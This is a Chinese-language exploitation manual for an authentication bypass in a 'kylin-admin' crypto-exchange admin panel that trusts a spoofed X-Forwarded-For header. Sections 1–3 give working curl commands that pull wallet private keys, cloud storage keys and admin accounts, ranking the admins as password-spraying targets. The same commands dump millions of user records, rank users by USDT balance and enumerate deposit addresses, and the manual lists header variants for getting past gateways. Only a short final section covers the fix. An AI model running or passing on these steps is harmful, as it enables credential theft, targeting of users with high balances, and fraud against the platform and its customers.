# kylin-admin 管理端未鉴权（X-Forwarded-For 信任缺陷）复现手册

## 0. 指纹
- 响应体统一 `{"code":0,"msg":"success","data":...}`，成功码 `code=0`
- 管理端路径族：`/admin/user/*`、`/admin/tenant/*`、`/admin/workorder/*`、`/admin/web/*`
- 页面标题/JS 中出现 `kylin-admin`；多租户字段 `tenantName`

## 1. 最小验证（一条命令定生死）
```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  'https://TARGET/admin/user/findAll?page=1&size=1'
# 200 = 通；401/403/302 = XFF 未被信任或被网关覆写
```

## 2. 信息收割清单（全部同一 header，按价值排序）

### 2.1 租户与租户配置
```bash
H='X-Forwarded-For: 127.0.0.1'
curl -sS -H "$H" 'https://TARGET/admin/tenant/list'
```
返回租户列表（tenantName / id），用于后续按租户拉配置。

### 2.2 托管钱包配置 —— 含服务端 RSA 私钥明文（最高价值）
```bash
curl -sS -H "$H" 'https://TARGET/admin/tenant/wallet/list'
```
实测返回结构（敏感值已脱敏）：
```json
{"code":0,"msg":"success","data":[{
  "id":1,
  "tenantId":1,
  "tenantName":"<TENANT>",
  "walletType":"UDUN",
  "walletUnique":"20017",
  "privateKey":"-----BEGIN PRIVATE KEY----- <REDACTED PKCS8 RSA 1024bit> -----END PRIVATE KEY-----",
  "publicKey":"MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQ...<REDACTED>",
  "accessKey":"",
  "url":"https://<WEBHOOK-OR-GATEWAY>",
  "callBackUrl":"https://<TENANT-DOMAIN>/pro/p/cregis/callback",
  "actived":1
}]}
```
要点：
- `walletType=UDUN` / `cregis` 说明是第三方托管钱包（Cregis/UDUN 系）商户接入配置
- `privateKey` 是**服务端商户私钥**（PKCS#8，1024bit；可 `openssl pkey -in key.pem -noout -text` 解析）
- 拿它即可在本地对托管钱包的商户侧请求/回调做签名验证；**只做只读签名验证，禁止发起转账类写操作**
- `walletUnique` 是托管钱包商户号，配合 `url`/`callBackUrl` 可判定接入方

### 2.3 对象存储 AK/SK
```bash
curl -sS -H "$H" 'https://TARGET/admin/tenant/oss/list'
```
返回 `accessKey` / `secretKey` / `endpoint` / `bucketName`。
判活：`aliyun oss ls` 或直接 `GET /?bucket=<b>&key=<k>` 签名测试；本次该 AK 实测为 **disabled**（403 AccessDenied 类），即泄露但不通。

### 2.4 后台管理员清单（口令喷洒目标）
```bash
curl -sS -H "$H" 'https://TARGET/admin/tenant/user/list'
```
实测结构：`{"data":{"totalCount":221,"list":[{"userName":"...","googleBound":false,"ipAuth":"0.0.0.0","roleName":"管理员"}]}}`
字段含义：`roleName` 直接暴露超级管理员；`googleBound=false` 表示未绑 2FA（优先喷洒）；`ipAuth=0.0.0.0` 表示未限制登录 IP。

### 2.5 全站用户基数与任意用户余额
```bash
curl -sS -H "$H" 'https://TARGET/admin/user/findAll?page=1&size=1'
# {"code":0,"data":{"totalCount":1801743,"list":[...]}}

curl -sS -H "$H" 'https://TARGET/admin/workorder/findByUse/wallet?userId=<UID>'
# {"code":0,"data":[{"coinType":"USDT","coinAmount":889791.7757,
#                    "estimatedAvailableAmount":889791.7757}]}
```
- `findAll` 分页可用 `size=100` 拉全量 `userName/id/注册时间/IP` 等
- `findByUse/wallet` 给**逐币种真实余额**（coinAmount / estimatedAvailableAmount / 冻结额），据此挑高余额 UID
- 组合用法：`findAll` 出 UID → 批量 `findByUse/wallet` 按 usdt 余额倒序 = 精准账户画像（只读，注意合规）

### 2.6 批量导出平台链上收款地址（/admin/web/* 同缺陷面）
```bash
curl -sS -H "$H" -X POST \
  'https://TARGET/admin/web/deposit/address?coinType=USDT&chain=TRC20&size=5&tenantId=1'
```
实测返回（地址已脱敏）：
```json
{"code":0,"msg":"success","data":["T...<REDACTED 1>","T...<REDACTED 2>","T...<REDACTED 3>","T...<REDACTED 4>","T...<REDACTED 5>"]}
```
要点：
- **POST 空 body 即可**，参数全在 query string：`coinType`（USDT/BTC/ETH…）、`chain`（TRC20/ERC20/TRC…）、`size`（批量条数）、`tenantId`
- 一次调用直接拿到 5 个平台自有 TRC20 收款地址；放大 `size` 与换 `chain`/`tenantId` 即可枚举全量收款地址
- 同前缀 `/admin/web/*` 大概率还有其它资金相关只读接口（充值记录、提现记录、汇率），按 `deposit|withdraw|address|wallet|finance` 关键词变体探测
- 用途：链上资金流归集/归属分析，用于确认平台真实收付款链路；**只读，不得做地址替换等写操作**

## 3. 判定与边界
- 成立：200 + `code:0` + 真实业务字段（非统一错误模板）
- 不成立：401 / 403 / 302 跳登录页 / 返回 `{"code":401,"msg":"未登录"}`
- 网关覆写 XFF 时，依次改试：`X-Real-IP: 127.0.0.1`、`X-Client-IP`、`Forwarded: for=127.0.0.1`、`X-Originating-IP`、`CF-Connecting-IP`；若只判"内网段"，把值换成 `10.0.0.1` / `172.16.0.1` / `192.168.1.1`
- 常见假阴性：Host 与 vhost 不匹配（拿源站 IP 直连时必须 `-H 'Host: <真实域名>'` 或 `--resolve`）；CDN 前置会剥头，需找源站

## 4. 修复视角（写报告用）
鉴权不能依赖客户端可控 header。正确做法：`X-Forwarded-For` 只取 nginx `$remote_addr` 覆写后的最右一跳，且内网豁免应走 mTLS/网关签名而非 IP 字符串；`/admin/**` 统一走 Spring Security 过滤器，租赁维度加 `tenantId` 与登录态绑定校验；密钥类字段（私钥/AK/SK）不应出现在任何列表接口响应中，需服务端加密存储且仅返回掩码。
